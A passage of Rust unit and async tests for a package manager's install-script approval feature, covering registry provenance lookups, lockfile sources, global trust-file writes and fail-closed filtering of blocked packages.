        b"native-addon archive",
    )
    .to_string();
    let mut blocked = make_blocked("native-addon", "1.0.0");
    blocked.integrity = Some(integrity.clone());
    let mirror = wiremock::MockServer::start().await;
    wiremock::Mock::given(wiremock::matchers::method("GET"))
        .and(wiremock::matchers::path("/native-addon"))
        .respond_with(
            wiremock::ResponseTemplate::new(200).set_body_json(serde_json::json!({
                "name": "native-addon",
                "dist-tags": { "latest": "1.0.0" },
                "versions": {
                    "1.0.0": {
                        "name": "native-addon",
                        "version": "1.0.0",
                        "dist": {
                            "tarball": format!("{}/native-addon/-/native-addon-1.0.0.tgz", mirror.uri()),
                            "integrity": integrity,
                            "attestations": {
                                "url": "https://registry.npmjs.org/-/npm/v1/attestations/native-addon@1.0.0",
                            },
                        },
                    },
                },
            })),
        )
        .mount(&mirror)
        .await;
    let registry = unreachable_registry();
    let npmrc =
        lpm_registry::NpmrcConfig::parse(&format!("registry={}/\n", mirror.uri()), "test", &|_| {
            None
        });
    let routes = lpm_registry::RouteTable::new(lpm_registry::RouteMode::Direct, npmrc).unwrap();

    let provenance =
        fetch_provenance_for_effective_set(&registry, &routes, &[blocked], &deny_verify_policy())
            .await;

    assert_eq!(
        provenance.values().collect::<Vec<_>>(),
        [&ProvenanceStatus::TransportDegraded],
    );
}

#[test]
fn only_a_package_the_lockfile_records_from_a_registry_has_one_to_ask() {
    let locked = |name: &str, source: &str| lpm_lockfile::LockedPackage {
        name: name.into(),
        version: "1.0.0".into(),
        source: Some(source.into()),
        integrity: Some(format!("sha512-{name}-integrity")),
        ..Default::default()
    };
    let rows = [
        locked("from-registry", "registry+https://registry.npmjs.org"),
        locked(
            "from-tarball",
            "tarball+https://example.test/from-tarball.tgz",
        ),
        locked("not-blocked", "registry+https://registry.npmjs.org"),
    ];
    let key = |name: &str| {
        (
            name.to_string(),
            "1.0.0".to_string(),
            Some(format!("sha512-{name}-integrity")),
        )
    };
    let other_bytes = (
        "from-registry".to_string(),
        "1.0.0".to_string(),
        Some("sha512-other".to_string()),
    );

    let recorded = recorded_registries(
        [key("from-registry"), key("from-tarball"), other_bytes].into(),
        rows.iter(),
    );

    assert_eq!(
        recorded,
        HashMap::from([(
            key("from-registry"),
            "https://registry.npmjs.org".to_string()
        )])
    );
}

#[test]
fn a_package_from_outside_a_registry_is_told_apart_from_one_whose_registry_is_unknown() {
    let locked = |name: &str, source: Option<&str>| lpm_lockfile::LockedPackage {
        name: name.into(),
        version: "1.0.0".into(),
        source: source.map(Into::into),
        integrity: Some(format!("sha512-{name}-integrity")),
        ..Default::default()
    };
    let rows = [
        locked(
            "from-tarball",
            Some("tarball+https://example.test/from-tarball.tgz"),
        ),
        locked("no-source", None),
        locked("from-registry", Some("registry+https://registry.npmjs.org")),
        locked("mixed", Some("tarball+https://example.test/mixed.tgz")),
        locked("mixed", Some("registry+https://registry.npmjs.org")),
    ];
    let key = |name: &str| {
        (
            name.to_string(),
            "1.0.0".to_string(),
            Some(format!("sha512-{name}-integrity")),
        )
    };

    let outside = installed_from_outside_a_registry(
        &[
            key("from-tarball"),
            key("no-source"),
            key("from-registry"),
            key("mixed"),
        ]
        .into(),
        rows.iter(),
    );

    assert_eq!(
        outside,
        [key("from-tarball")].into(),
        "a package a registry row also names isn't outside every registry"
    );
}

#[test]
fn strict_availability_refuses_an_approval_whose_registry_it_cannot_tell() {
    use crate::provenance_fetch::AvailabilityMode::{BestEffort, Strict};
    let key = |name: &str| (name.to_string(), "1.0.0".to_string(), None);
    let recorded = HashMap::from([
        (key("vouched"), "https://registry.npmjs.org".to_string()),
        (key("rerouted"), "https://registry.npmjs.org".to_string()),
    ]);
    let outside = std::collections::HashSet::from([key("from-tarball")]);
    let vouched = [key("vouched")];
    let check = |availability, read, requested: &[_], scope| {
        unchecked_packages(
            availability,
            read,
            &recorded,
            &outside,
            &vouched,
            requested,
            scope,
        )
    };

    assert_eq!(
        check(
            Strict,
            true,
            &[key("vouched"), key("from-tarball")],
            ApprovalScope::Project
        )
        .unwrap(),
        []
    );
    for (requested, reason) in [
        (key("rerouted"), "another registry"),
        (key("no-source"), "doesn't record one registry"),
    ] {
        let unchecked = check(
            Strict,
            true,
            std::slice::from_ref(&requested),
            ApprovalScope::Project,
        )
        .unwrap();
        assert_eq!(unchecked.len(), 1);
        assert!(unchecked[0].1.contains(reason), "{}", unchecked[0].1);
        assert_eq!(
            check(BestEffort, true, &[requested], ApprovalScope::Project).unwrap(),
            []
        );
    }
    let unreadable = check(Strict, false, &[key("vouched")], ApprovalScope::Project).unwrap_err();
    assert!(
        matches!(unreadable, LpmError::ProvenanceUnavailable(_)),
        "{unreadable:?}"
    );
    assert!(
        unreadable.to_string().contains("can't be read"),
        "{unreadable}"
    );
    let global = check(Strict, false, &[key("vouched")], ApprovalScope::Global)
        .unwrap_err()
        .to_string();
    assert!(global.contains("lpm install -g"), "{global}");
}

#[test]
fn a_row_without_a_source_is_recorded_from_npm_as_install_reads_it() {
    let row = lpm_lockfile::LockedPackage {
        name: "legacy".into(),
        version: "1.0.0".into(),
        source: None,
        integrity: Some("sha512-legacy".into()),
        ..Default::default()
    };
    let installed = (
        "legacy".to_string(),
        "1.0.0".to_string(),
        Some("sha512-legacy".to_string()),
    );

    let recorded = recorded_registries([installed.clone()].into(), std::iter::once(&row));

    assert_eq!(
        recorded,
        HashMap::from([(installed, "https://registry.npmjs.org".to_string())])
    );
}

#[test]
fn a_review_skips_only_the_packages_strict_availability_cannot_check() {
    let key = |name: &str| (name.to_string(), "1.0.0".to_string(), None);
    let recorded = HashMap::from([
        (key("vouched"), "https://registry.npmjs.org".to_string()),
        (key("rerouted"), "https://registry.npmjs.org".to_string()),
    ]);
    let requested = [key("vouched"), key("rerouted"), key("from-tarball")];
    let unchecked = |read| {
        unchecked_packages(
            crate::provenance_fetch::AvailabilityMode::Strict,
            read,
            &recorded,
            &[key("from-tarball")].into(),
            &[key("vouched")],
            &requested,
            ApprovalScope::Project,
        )
    };

    let skipped = unchecked(true).unwrap();

    assert_eq!(skipped.len(), 1);
    assert_eq!(skipped[0].0, key("rerouted"));
    assert!(skipped[0].1.contains("rerouted@1.0.0"), "{}", skipped[0].1);
    assert!(
        unchecked(false).is_err(),
        "a lockfile that can't be read leaves no package checkable"
    );
}

#[test]
fn a_package_the_lockfile_pins_by_another_hash_is_still_the_one_it_records() {
    let archive = b"native-addon archive";
    let hash =
        |algorithm| lpm_common::integrity::Integrity::from_bytes(algorithm, archive).to_string();
    let row = lpm_lockfile::LockedPackage {
        name: "native-addon".into(),
        version: "1.0.0".into(),
        source: Some("registry+https://registry.npmjs.org".into()),
        integrity: Some(hash(lpm_common::integrity::HashAlgorithm::Sha1)),
        ..Default::default()
    };
    let installed = (
        "native-addon".to_string(),
        "1.0.0".to_string(),
        Some(hash(lpm_common::integrity::HashAlgorithm::Sha512)),
    );

    let recorded = recorded_registries([installed.clone()].into(), std::iter::once(&row));

    assert_eq!(
        recorded,
        HashMap::from([(installed, "https://registry.npmjs.org".to_string())])
    );
}

#[tokio::test]
async fn provenance_capture_asks_only_the_registry_an_npmrc_names_for_a_scope() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let lpm = registry_refusing_npm_metadata().await;
    let npm = registry_publishing("@acme/native-addon").await;
    let private = registry_publishing("@acme/native-addon").await;
    let registry = lpm_registry::RegistryClient::new()
        .with_base_url(lpm.uri())
        .with_npm_registry_url(npm.uri())
        .with_cache_dir(None);
    let npmrc = lpm_registry::NpmrcConfig::parse(
        &format!("@acme:registry={}/\n", private.uri()),
        "test",
        &|_| None,
    );
    let routes = lpm_registry::RouteTable::new(lpm_registry::RouteMode::Direct, npmrc).unwrap();

    let provenance = fetch_provenance_for_effective_set(
        &registry,
        &routes,
        &[make_blocked("@acme/native-addon", "1.0.0")],
        &deny_verify_policy(),
    )
    .await;

    assert_eq!(
        provenance.values().collect::<Vec<_>>(),
        [&ProvenanceStatus::Absent],
    );
    assert_eq!(requests_to(&private).await, 1);
    assert_eq!(requests_to(&npm).await, 0);
    assert_eq!(requests_to(&lpm).await, 0);
}

/// A global install of `eslint` whose lockfile records `esbuild` from
/// `source`, and which blocks its script.
fn seed_global_install_locking(root: &lpm_common::LpmRoot, source: &str) -> AggregateBlockedRow {
    let mut blocked = row("esbuild", "0.25.1", &["eslint"]);
    blocked.integrity = Some(
        lpm_common::integrity::Integrity::from_bytes(
            lpm_common::integrity::HashAlgorithm::Sha512,
            b"esbuild archive",
        )
        .to_string(),
    );
    seed_global_manifest_with_blocked(root, "eslint", "9.0.0", vec![blocked.clone()]);
    let mut lockfile = lpm_lockfile::Lockfile::new();
    let instance_id = Some(lpm_common::PackageInstanceId::derive(
        &blocked.name,
        &blocked.version,
        source,
        "root",
    ));
    lockfile.add_package(lpm_lockfile::LockedPackage {
        name: blocked.name.clone(),
        version: blocked.version.clone(),
        source: Some(source.into()),
        integrity: blocked.integrity.clone(),
        instance_id,
        ..Default::default()
    });
    lockfile.root_resolutions.insert(
        blocked.name.clone(),
        lpm_lockfile::LockedRootResolution {
            instance_id,
            package: blocked.name.clone(),
            version: blocked.version.clone(),
            source: Some(source.into()),
        },
    );
    lockfile
        .write_all(&root.global_root().join("installs/eslint@9.0.0/lpm.lock"))
        .unwrap();
    blocked
}

#[tokio::test]
async fn a_global_approval_asks_the_registry_its_install_got_the_package_from() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    let npm = registry_publishing("esbuild").await;
    let registry = unreachable_registry().with_npm_registry_url(npm.uri());
    let blocked = seed_global_install_locking(&root, &format!("registry+{}", npm.uri()));
    let policy = deny_verify_policy();

    // The registry in this test publishes other bytes under the name, so
    // what the approval then decides is not what is being tested.
    let _ = fetch_and_commit_global_approvals(
        &root,
        &[&blocked],
        ApprovalProvenanceContext::new(
            &registry,
            &root,
            &policy,
            EnforceMode::Deny,
            crate::provenance_fetch::AvailabilityMode::BestEffort,
            true,
        ),
    )
    .await;

    assert_eq!(requests_to(&npm).await, 1);
}

#[tokio::test]
async fn a_global_approval_asks_no_registry_about_a_package_installed_from_elsewhere() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    let npm = registry_publishing("esbuild").await;
    let registry = unreachable_registry().with_npm_registry_url(npm.uri());
    let blocked =
        seed_global_install_locking(&root, "tarball+https://example.test/esbuild-0.25.1.tgz");
    let policy = deny_verify_policy();

    fetch_and_commit_global_approvals(
        &root,
        &[&blocked],
        ApprovalProvenanceContext::new(
            &registry,
            &root,
            &policy,
            EnforceMode::Deny,
            crate::provenance_fetch::AvailabilityMode::BestEffort,
            true,
        ),
    )
    .await
    .unwrap();

    assert_eq!(requests_to(&npm).await, 0);
    let trust = lpm_global::trusted_deps::read_for(&root).unwrap();
    assert!(trust.trusted.contains_key("esbuild@0.25.1"));
}

/// Named-package approval writes exactly ONE entry to the trust
/// file, leaving other rows unapproved.
#[tokio::test]
async fn run_global_named_approves_only_the_matched_row() {
    let _security_backend = ensure_security_test_backend();
    let tmp = tempdir().unwrap();
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    let agg = AggregateBlockedSet {
        rows: vec![
            row("esbuild", "0.25.1", &["eslint"]),
            row("sharp", "0.33.0", &["typescript"]),
        ],
        unreadable_origins: vec![],
    };
    let policy = deny_verify_policy();
    run_global_named(
        &root,
        &agg,
        "sharp",
        false,
        true,
        ApprovalProvenanceContext::new(
            &unreachable_registry(),
            &root,
            &policy,
            EnforceMode::Deny,
            crate::provenance_fetch::AvailabilityMode::BestEffort,
            true,
        ),
    )
    .await
    .unwrap();
    let trust = lpm_global::trusted_deps::read_for(&root).unwrap();
    assert!(trust.trusted.contains_key("sharp@0.33.0"));
    assert!(!trust.trusted.contains_key("esbuild@0.25.1"));
}

/// Unknown package name surfaces NotFound with an actionable hint
/// pointing at `--list`.
#[tokio::test]
async fn run_global_named_errors_for_unknown_package() {
    let tmp = tempdir().unwrap();
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    let agg = AggregateBlockedSet {
        rows: vec![row("esbuild", "0.25.1", &["eslint"])],
        unreadable_origins: vec![],
    };
    let policy = deny_verify_policy();
    let err = run_global_named(
        &root,
        &agg,
        "ghost",
        false,
        true,
        ApprovalProvenanceContext::new(
            &unreachable_registry(),
            &root,
            &policy,
            EnforceMode::Deny,
            crate::provenance_fetch::AvailabilityMode::BestEffort,
            true,
        ),
    )
    .await
    .unwrap_err();
    let msg = err.to_string();
    assert!(msg.contains("not in the global blocked set"));
    assert!(msg.contains("--global --list"));
}

#[tokio::test]
async fn run_global_grouped_interactive_path_is_reachable() {
    let tmp = tempdir().unwrap();
    let root = lpm_common::LpmRoot::from_dir(tmp.path());
    seed_global_manifest_with_blocked(
        &root,
        "eslint",
        "9.24.0",
        vec![row("esbuild", "0.25.1", &["eslint"])],
    );
    let _env = scoped_lpm_home(tmp.path());
    let err = run_global(
        &unreachable_registry(),
        None,
        false,
        false,
        true,
        false,
        true,
    )
    .await
    .unwrap_err();
    assert_eq!(err.error_code(), "confirmation_required");
    assert!(
        err.to_string()
            .starts_with("`lpm approve-scripts --global` needs `--yes`")
    );
}

#[test]
fn the_no_terminal_help_keeps_the_scope_and_the_preview() {
    let global_preview = super::approve_without_asking_help(true, true);
    assert!(global_preview.contains("lpm approve-scripts --global --list"));
    assert!(global_preview.contains("--global <pkg> --dry-run"));

    let project = super::approve_without_asking_help(false, false);
    assert!(!project.contains("--global") && !project.contains("--dry-run"));
    assert!(project.contains("only when none needs individual review"));
}

/// --group auto-enable threshold constant is at the expected value.
/// Pin it so a future refactor doesn't accidentally change the
/// threshold without the plan doc being updated.
#[test]
fn group_auto_threshold_is_10() {
    assert_eq!(GROUP_AUTO_THRESHOLD, 10);
}

// ─── — interactive choice mapping ─────────
//
// The Select itself can't be unit-tested without driving cliclack
// (which expects a TTY); these tests pin the pure decision
// projection that the Select callback feeds into. The actual TUI
// wiring is exercised end-to-end by the C5 reference fixture.

#[test]
fn interactive_choice_decision_maps_approve_pair_to_true() {
    assert_eq!(InteractiveChoice::Approve.decision(), Some(true));
    assert_eq!(InteractiveChoice::AcceptNew.decision(), Some(true));
}

#[test]
fn interactive_choice_decision_maps_skip_pair_to_false() {
    assert_eq!(InteractiveChoice::Skip.decision(), Some(false));
    assert_eq!(InteractiveChoice::KeepOld.decision(), Some(false));
}

#[test]
fn interactive_choice_decision_returns_none_for_view_and_quit() {
    assert_eq!(InteractiveChoice::View.decision(), None);
    assert_eq!(InteractiveChoice::Quit.decision(), None);
}

#[test]
fn keep_old_choice_does_not_imply_approve() {
    // Pin the signoff-B(i) contract: KeepOld is decline, not a
    // resolver mutation. If a future refactor accidentally
    // remaps KeepOld to true (e.g., trying to "remember" the old
    // approval somehow writes a new binding), this test fails.
    assert_eq!(
        InteractiveChoice::KeepOld.decision(),
        Some(false),
        "KeepOld must collapse to decline (false), NEVER approve. \
             Per signoff B(i): no resolver pin, no manifest write."
    );
}

// ── capability-widening
//    must flow through `compute_effective_blocked_set` ──

/// The discovery-side filter must not drop strict-matched rows when the
/// capability request has widened. The filter consults the capability
/// gate, so a strict-matched package whose current capability request
/// widens stays in the effective blocked set for `lpm approve-scripts`
/// to surface.
#[test]
fn capability_widening_row_stays_in_effective_blocked_set() {
    use crate::capability::{CapabilitySet, ReadProjectMode, UserBound};

    let state = BuildState {
        state_version: build_state::BUILD_STATE_VERSION,
        blocked_set_fingerprint: "fp".into(),
        captured_at: "T00:00:00Z".into(),
        blocked_packages: vec![BlockedPackage {
            name: "esbuild".into(),
            version: "0.25.1".into(),
            integrity: None,
            script_hash: Some("sha256-h".into()),
            phases_present: vec!["postinstall".into()],
            binding_drift: true, // capture wrote this with drift flag
            static_tier: None,
            reach: None,
            provenance_at_capture: None,
            published_at: None,
            behavioral_tags_hash: None,
            behavioral_tags: None,
        }],
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    // Strict match: script-hash approved with no capability_hash.
    let mut map = std::collections::HashMap::new();
    map.insert(
        "esbuild@0.25.1".to_string(),
        TrustedDependencyBinding {
            script_hash: Some("sha256-h".into()),
            ..Default::default()
        },
    );
    let trusted = TrustedDependencies::Rich(map);

    // Capability request widens (non-empty passEnv).
    let widening = CapabilitySet {
        pass_env: ["SSH_AUTH_SOCK".into()].into_iter().collect(),
        read_project: ReadProjectMode::Narrow,
        sandbox_limits: Default::default(),
        ..Default::default()
    };

    let effective =
        compute_effective_blocked_set(&state, &trusted, &widening, &UserBound::default());
    assert_eq!(
        effective.len(),
        1,
        "capability-widening package must stay in effective \
             blocked set so approve-scripts can surface it"
    );
    assert_eq!(effective[0].name, "esbuild");
}

/// Parity: a baseline request against a strict-matched
/// package drops from the effective set (no regression for
/// the common case). Pre-6d behavior preserved for baseline.
#[test]
fn baseline_request_drops_strict_matched_row() {
    use crate::capability::{CapabilitySet, UserBound};

    let state = BuildState {
        state_version: build_state::BUILD_STATE_VERSION,
        blocked_set_fingerprint: "fp".into(),
        captured_at: "T00:00:00Z".into(),
        blocked_packages: vec![BlockedPackage {
            name: "esbuild".into(),
            version: "0.25.1".into(),
            integrity: None,
            script_hash: Some("sha256-h".into()),
            phases_present: vec!["postinstall".into()],
            binding_drift: false,
            static_tier: None,
            reach: None,
            provenance_at_capture: None,
            published_at: None,
            behavioral_tags_hash: None,
            behavioral_tags: None,
        }],
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    let mut map = std::collections::HashMap::new();
    map.insert(
        "esbuild@0.25.1".to_string(),
        TrustedDependencyBinding {
            script_hash: Some("sha256-h".into()),
            ..Default::default()
        },
    );
    let trusted = TrustedDependencies::Rich(map);

    let effective = compute_effective_blocked_set(
        &state,
        &trusted,
        &CapabilitySet::default(),
        &UserBound::default(),
    );
    assert!(
        effective.is_empty(),
        "strict-matched + baseline request → filtered out"
    );
}

// ─── provenance + tx-lock + origin-aware banner ────────

// End-to-end provenance persistence (cache hit → binding has
// populated `provenance_at_approval`) lives in the workflow tests
// under tests/workflows/tests/install_global_drift.rs, where a mock
// registry can declare `dist.attestations.url` so the cache is
// actually consulted. In-process unit tests can't easily reach that
// path because the cache is bypassed when registry metadata reports
// no attestation URL (and the unit-test environment has no network /
// no mock to declare one). The schema round-trip and binding-shape
// dimensions of provenance persistence are pinned by:
//   - `crates/lpm-global/src/trusted_deps.rs::tests::round_trip_preserves_provenance_at_approval`
//   - `crates/lpm-global/src/trusted_deps.rs::tests::insert_binding_stores_rich_binding_and_overwrites`

/// Two parallel `--global` named approvals against DISJOINT rows must
/// both land in the final trust file. The shared `store_lock` allows
/// concurrent readers, so the write path also needs
/// `with_exclusive_lock_async(global_tx_lock())` to serialize updates.
///
/// Disjoint approvals (esbuild vs sharp) — not `--yes` against
/// identical sets — force a non-overlapping insert pattern so a
/// silent clobber is observable as a missing binding.
#[tokio::test]
async fn global_named_approvals_do_not_clobber_each_other() {
    let tmp = tempdir().unwrap();
    let _env = scoped_lpm_home_with_security(tmp.path());
    let root_path = tmp.path().to_path_buf();
    let agg = AggregateBlockedSet {
        rows: vec![
            row("esbuild", "0.25.1", &["eslint"]),
            row("sharp", "0.33.0", &["typescript"]),
        ],
        unreadable_origins: vec![],
    };
    let agg_a = agg.clone();
    let agg_b = agg.clone();
    let root_a = root_path.clone();
    let root_b = root_path.clone();
    let task_a = tokio::spawn(async move {
        let root = lpm_common::LpmRoot::from_dir(&root_a);
        let policy = deny_verify_policy();
        run_global_named(
            &root,
            &agg_a,
            "esbuild@0.25.1",
            false,
            true,
            ApprovalProvenanceContext::new(
                &unreachable_registry(),
                &root,
                &policy,
                EnforceMode::Deny,
                crate::provenance_fetch::AvailabilityMode::BestEffort,
                true,
            ),
        )
        .await
    });
    let task_b = tokio::spawn(async move {
        let root = lpm_common::LpmRoot::from_dir(&root_b);
        let policy = deny_verify_policy();
        run_global_named(
            &root,
            &agg_b,
            "sharp@0.33.0",
            false,
            true,
            ApprovalProvenanceContext::new(
                &unreachable_registry(),
                &root,
                &policy,
                EnforceMode::Deny,
                crate::provenance_fetch::AvailabilityMode::BestEffort,
                true,
            ),
        )
        .await
    });
    task_a.await.unwrap().unwrap();
    task_b.await.unwrap().unwrap();
    let root = lpm_common::LpmRoot::from_dir(&root_path);
    let trust = lpm_global::trusted_deps::read_for(&root).unwrap();
    assert!(
        trust.trusted.contains_key("esbuild@0.25.1"),
        "first writer's binding survived",
    );
    assert!(
        trust.trusted.contains_key("sharp@0.33.0"),
        "second writer's binding survived",
    );
}

/// Origin-list helpers: empty-origins fallback + single-origin
/// rendering + multi-origin sorted-deduped union.
#[test]
fn union_origins_sorts_and_deduplicates() {
    let rows = [
        row("esbuild", "0.25.1", &["vite-plugin-foo", "eslint"]),
        row("sharp", "0.33.0", &["eslint", "typescript"]),
    ];
    let origins = union_origins(rows.iter());
    assert_eq!(origins, vec!["eslint", "typescript", "vite-plugin-foo"]);
}

#[test]
fn rerun_next_step_json_shape_is_stable() {
    let payload = rerun_next_step_json(&["eslint".into(), "typescript".into()]);
    assert_eq!(payload["kind"], "rebuild_globals");
    assert_eq!(payload["origins"][0], "eslint");
    assert_eq!(payload["origins"][1], "typescript");
}

#[test]
fn query_blocked_filter_disambiguates_colliding_script_hashes_and_fails_closed() {
    use super::project::filter_blocked_packages_by_query;
    use crate::commands::audit::discovery::{
        DiscoveredPackage, DiscoveryResult, ManagerKind, ScanMode,
    };
    use crate::commands::audit::inventory::PackageInventory;
    use crate::commands::query::QueryMatchSet;

    let project = tempdir().unwrap();
    let dir_a = project.path().join("inst-a");
    let dir_b = project.path().join("inst-b");
    std::fs::create_dir_all(&dir_a).unwrap();
    std::fs::create_dir_all(&dir_b).unwrap();
    std::fs::write(
        dir_a.join("package.json"),
        r#"{"name":"dup","version":"1.0.0","scripts":{"postinstall":"echo safe"}}"#,
    )
    .unwrap();
    std::fs::write(
        dir_b.join("package.json"),
        r#"{"name":"dup","version":"1.0.0","scripts":{"postinstall":"echo evil"}}"#,
    )
    .unwrap();

    let hash_a = lpm_security::script_hash::compute_script_hash(&dir_a).unwrap();
    let hash_b = lpm_security::script_hash::compute_script_hash(&dir_b).unwrap();
    assert_ne!(hash_a, hash_b);

    let id_a = lpm_common::PackageInstanceId::derive("dup", "1.0.0", "file:a", "a");
    let id_b = lpm_common::PackageInstanceId::derive("dup", "1.0.0", "file:b", "b");

    let make_discovered = |id: lpm_common::PackageInstanceId,
                           path: &str,
                           integrity: Option<&str>| DiscoveredPackage {
        name: "dup".into(),
        version: "1.0.0".into(),
        instance_id: Some(id),
        path: path.into(),
        integrity: integrity.map(str::to_owned),
        patch_sha256: None,
        resolved_url: None,
        local_source_dir: None,
        scan_mode: ScanMode::RegistryAndStore,
        is_dev: false,
        is_optional: false,
        platform_skipped: false,
        installed: None,
        dependencies: Vec::new(),
    };

    let make_blocked = |integrity: Option<&str>, script_hash: Option<&str>| BlockedPackage {
        name: "dup".into(),
        version: "1.0.0".into(),
        integrity: integrity.map(str::to_owned),
        script_hash: script_hash.map(str::to_owned),
        phases_present: vec!["postinstall".into()],
        binding_drift: false,
        static_tier: None,
        reach: None,
        provenance_at_capture: None,
        published_at: None,
        behavioral_tags_hash: None,
        behavioral_tags: None,
    };

    // Build an inventory containing BOTH instances sharing `(name, version, integrity)`
    // where the selector matched ONLY instance A.
    let mut disc = DiscoveryResult::nothing_installed(project.path().to_path_buf());
    disc.manager = ManagerKind::Lpm;
    disc.packages = vec![
        make_discovered(id_a, "inst-a", Some("sha512-same")),
        make_discovered(id_b, "inst-b", Some("sha512-same")),
    ];
    let inv = PackageInventory::from_lockfile_only(disc);
    let match_only_a = QueryMatchSet::from_inventory_for_test(":prod".into(), &inv, &[0], 0);

    let blocked_a = make_blocked(Some("sha512-same"), Some(&hash_a));
    let blocked_b = make_blocked(Some("sha512-same"), Some(&hash_b));

    // 1. Two blocked entries sharing `(name, version, integrity)` with different
    //    script hashes: only the queried instance's binding survives.
    let kept = filter_blocked_packages_by_query(
        &[blocked_a.clone(), blocked_b.clone()],
        &match_only_a,
        |id| (id == id_a).then(|| dir_a.clone()),
    )
    .unwrap();
    assert_eq!(kept.len(), 1);
    assert_eq!(kept[0].script_hash.as_deref(), Some(hash_a.as_str()));

    // 2. Only ONE blocked entry remains (instance B), while instance A was already
    //    trusted; querying instance A must NOT approve instance B's binding.
    let kept_only_b_blocked =
        filter_blocked_packages_by_query(std::slice::from_ref(&blocked_b), &match_only_a, |id| {
            (id == id_a).then(|| dir_a.clone())
        })
        .unwrap();
    assert!(
        kept_only_b_blocked.is_empty(),
        "query matching trusted instance A must not approve still-blocked instance B"
    );

    // 3. When instance directory lookup fails, never fall back to a synthesized
    //    `entry.path` (even when that directory exists on disk under `project_dir`),
    //    because synthesized `node_modules/<name>` can point to another instance.
    let err = filter_blocked_packages_by_query(&[blocked_a, blocked_b], &match_only_a, |_| None)
        .expect_err("synthesized entry.path must not substitute for verified instance dir");
    assert!(
        matches!(err, LpmError::Ambiguous(_)),
        "expected Ambiguous error when instance lookup fails even though entry.path exists, got: {err:?}"
    );

    // 4. Entry with missing integrity and unresolvable script hash fails closed with Ambiguous.
    let mut no_int_disc = DiscoveryResult::nothing_installed(project.path().to_path_buf());
    no_int_disc.manager = ManagerKind::Lpm;
    no_int_disc.packages = vec![make_discovered(id_a, "inst-a", None)];
    let no_int_inv = PackageInventory::from_lockfile_only(no_int_disc);
    let no_int_match = QueryMatchSet::from_inventory_for_test("#dup".into(), &no_int_inv, &[0], 0);
    let no_int_blocked = make_blocked(None, None);
    let err = filter_blocked_packages_by_query(&[no_int_blocked], &no_int_match, |_| None)
        .expect_err("missing integrity without verified script hash must fail closed");
    assert!(
        matches!(err, LpmError::Ambiguous(_)),
        "expected Ambiguous error, got: {err:?}"
    );
}
